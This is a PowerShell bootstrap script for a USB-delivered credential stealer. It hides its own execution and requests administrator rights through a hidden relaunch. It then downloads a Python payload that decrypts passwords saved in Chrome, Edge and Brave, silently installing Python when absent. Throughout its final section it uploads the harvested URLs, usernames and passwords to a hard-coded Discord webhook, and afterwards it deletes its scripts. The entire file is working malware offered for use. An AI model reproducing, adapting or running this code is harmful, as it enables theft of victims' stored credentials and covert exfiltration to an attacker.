# ============================================================
#  b.ps1 - bootstrap for decrypt_chrome_password.py
#  Repo: Azefayer/payloads_pass  (branch main, public)
#  Called from the Ducky Script via:
#    "iex (iwr '<raw>/b.ps1' -UseB).Content"
# ============================================================
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = 3072 } catch {}   # TLS 1.2

$Raw     = 'https://raw.githubusercontent.com/Azefayer/payloads_pass/main'
$Work    = Join-Path $env:TEMP 'bpcache'
$Csv     = Join-Path $env:TEMP 'browser_passwords.csv'
$Log     = Join-Path $Work 'run.log'
$Webhook = 'https://discord.com/api/webhooks/1553158762146041956/PGO6wrvCz1_pNBOuXiMfzRDLRXJyC-pBBneV1mmxEssVQV0LboI4uAyhxrBjr_FkT9nW'
$Elevate = $true       # one UAC prompt: needed for Chrome/Edge/Brave v20 keys

New-Item -ItemType Directory -Force -Path $Work | Out-Null

function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    (New-Object -TypeName Security.Principal.WindowsPrincipal -ArgumentList $id).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)
}

function New-Wc {
    $wc = New-Object Net.WebClient
    try {
        $wc.Proxy = [Net.WebRequest]::GetSystemWebProxy()
        $wc.Proxy.Credentials = [Net.CredentialCache]::DefaultCredentials
    } catch {}
    return $wc
}

# Returns @('python.exe') or @('py.exe','-3'); empty if no working Python
# (guards against the Microsoft Store python.exe stub).
function Get-Launcher {
    $cands = @()
    $c = Get-Command python.exe -ErrorAction SilentlyContinue
    if ($c) { $cands += ,@($c.Source) }
    $c = Get-Command py.exe -ErrorAction SilentlyContinue
    if ($c) { $cands += ,@($c.Source, '-3') }
    foreach ($lc in $cands) {
        $exe = $lc[0]
        $pre = @()
        if ($lc.Count -gt 1) { $pre = $lc[1..($lc.Count - 1)] }
        $o = & $exe @pre -c "print(1)" 2>$null
        if ($LASTEXITCODE -eq 0 -and ("$o".Trim() -eq '1')) { return @($lc) }
    }
    return @()
}

# --- one-time elevation (hidden child, same user) -------------
if ($Elevate -and -not (Test-Admin)) {
    $self = Join-Path $Work 'b.ps1'
    (New-Wc).DownloadString("$Raw/b.ps1") | Set-Content -Path $self -Encoding UTF8
    Start-Process powershell.exe -Verb RunAs -WindowStyle Hidden -ArgumentList @(
        '-NoProfile', '-WindowStyle', 'Hidden', '-ExecutionPolicy', 'Bypass',
        '-File', ('"' + $self + '"'))
    exit
}

# --- fetch the python payload ---------------------------------
$Py = Join-Path $Work 'bp.py'
(New-Wc).DownloadFile("$Raw/decrypt_chrome_password.py", $Py)

# --- Python: reuse, else silent per-machine install -----------
$cmd = @(Get-Launcher)   # @() keeps a single-item result as an array
if ($cmd.Count -eq 0) {
    $inst = Join-Path $Work 'pysetup.exe'
    (New-Wc).DownloadFile(
        'https://www.python.org/ftp/python/3.12.8/python-3.12.8-amd64.exe', $inst)
    Start-Process $inst -Wait -ArgumentList '/quiet', 'InstallAllUsers=1',
        'PrependPath=1', 'Include_pip=1', 'Include_launcher=1'
    $env:Path = [Environment]::GetEnvironmentVariable('Path', 'Machine') + ';' +
                [Environment]::GetEnvironmentVariable('Path', 'User')
    $cmd = @(Get-Launcher)   # @() keeps a single-item result as an array
}
if ($cmd.Count -eq 0) { exit }

$exe = $cmd[0]
$pre = @()
if ($cmd.Count -gt 1) { $pre = $cmd[1..($cmd.Count - 1)] }

# --- dependencies (silent, wheels only) -----------------------
& $exe @pre -c "import win32crypt, Cryptodome" 2>$null | Out-Null
if ($LASTEXITCODE -ne 0) {
    & $exe @pre -m pip --version 2>$null | Out-Null
    if ($LASTEXITCODE -ne 0) { & $exe @pre -m ensurepip --upgrade 2>$null | Out-Null }
    & $exe @pre -m pip install --quiet --disable-pip-version-check --no-input `
        --only-binary :all: pywin32 pycryptodomex 2>$null | Out-Null
}

# --- run ------------------------------------------------------
& $exe @pre $Py $Csv *> $Log

# --- exfil: CSV attachment + readable columns in Discord ------
if ($Webhook -and (Test-Path $Csv)) {
    $curl = Join-Path $env:SystemRoot 'System32\curl.exe'
    if (Test-Path $curl) {
        & $curl -s --max-time 20 -F "file=@$Csv" $Webhook | Out-Null
    }

    function Send-Hook([string]$text) {
        try {
            $j = @{ content = $text } | ConvertTo-Json -Compress
            $bytes = [Text.Encoding]::UTF8.GetBytes($j)
            Invoke-RestMethod -Uri $Webhook -Method Post -Body $bytes `
                -ContentType 'application/json; charset=utf-8' | Out-Null
            "webhook: sent $($text.Length) chars" |
                Add-Content -Path $Log -ErrorAction SilentlyContinue
        } catch {
            "webhook: $($_.Exception.Message)" |
                Add-Content -Path $Log -ErrorAction SilentlyContinue
        }
        Start-Sleep -Milliseconds 450   # stay under the webhook rate limit
    }

    function Cut([string]$s, [int]$n) {
        if (-not $s) { return '' }
        if ($s.Length -gt $n) { return $s.Substring(0, $n - 1) + '~' }
        return $s
    }

    try {
        $rows = @(Import-Csv -Path $Csv)
        $summary = ($rows | Group-Object browser |
                    ForEach-Object { "$($_.Name): $($_.Count)" }) -join ' | '
        Send-Hook ("**{0} identifiant(s)** - {1}" -f $rows.Count, $summary)

        $fence = [string][char]96 + [char]96 + [char]96
        $fmt = '{0,-7} {1,-38} {2,-24} {3}'
        $header = $fence + "text`n" + ($fmt -f 'BROWSER', 'URL', 'USER', 'PASSWORD')

        foreach ($g in ($rows | Group-Object browser)) {
            $buf = @()
            $size = $header.Length + 4
            foreach ($r in $g.Group) {
                $line = $fmt -f (Cut $r.browser 7), (Cut $r.url 38), `
                               (Cut $r.username 24), (Cut $r.password 30)
                if ($size + $line.Length + 1 -gt 1900 -and $buf.Count) {
                    Send-Hook ($header + "`n" + ($buf -join "`n") + "`n" + $fence)
                    $buf = @()
                    $size = $header.Length + 4
                }
                $buf += $line
                $size += $line.Length + 1
            }
            if ($buf.Count) {
                Send-Hook ($header + "`n" + ($buf -join "`n") + "`n" + $fence)
            }
        }
    } catch {}
}

# --- tidy up (CSV + log stay, scripts go) ---------------------
@($Py, $inst, (Join-Path $Work 'b.ps1')) |
    Where-Object { $_ -and (Test-Path $_) } |
    Remove-Item -Force -ErrorAction SilentlyContinue
